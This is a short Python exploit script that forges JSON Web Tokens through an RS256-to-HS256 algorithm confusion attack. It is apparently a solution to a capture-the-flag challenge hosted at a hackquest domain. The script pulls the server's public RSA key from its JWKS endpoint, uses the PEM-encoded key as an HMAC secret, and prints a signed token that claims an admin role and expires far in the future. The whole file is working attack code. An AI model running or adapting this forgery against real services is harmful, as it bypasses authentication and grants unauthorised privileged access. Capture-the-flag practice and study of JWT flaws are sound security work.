#!/usr/bin/env python3
"""Forge an HS256 token for Dr. Doome's Vault (RS256 -> HS256 confusion).

Usage: python3 forge.py [role]     # default: admin
"""
import sys, json, base64, hmac, hashlib, urllib.request
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

TARGET = "http://challenge.tcshackquest.com:29331"


def b64url(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64json(obj):
    return b64url(json.dumps(obj, separators=(",", ":")).encode())


def main():
    role = sys.argv[1] if len(sys.argv) > 1 else "admin"
    jwk = json.loads(
        urllib.request.urlopen(TARGET + "/.well-known/jwks.json", timeout=15).read()
    )["keys"][0]
    pad = lambda s: s + "=" * ((4 - len(s) % 4) % 4)
    n = int.from_bytes(base64.urlsafe_b64decode(pad(jwk["n"])), "big")
    e = int.from_bytes(base64.urlsafe_b64decode(pad(jwk["e"])), "big")
    pem = rsa.RSAPublicNumbers(e, n).public_key().public_bytes(
        serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo
    )

    header = {"typ": "JWT", "alg": "HS256", "kid": jwk["kid"]}
    payload = {
        "iss": "vault-countdown",
        "aud": "countdown-data-api",
        "sub": "shared_reader",
        "role": role,
        "iat": 1767225600,
        "exp": 4102444800,
        "jti": "shared-reader",
    }
    signing_input = (b64json(header) + "." + b64json(payload)).encode()
    sig = hmac.new(pem, signing_input, hashlib.sha256).digest()
    print(signing_input.decode() + "." + b64url(sig))


if __name__ == "__main__":
    main()
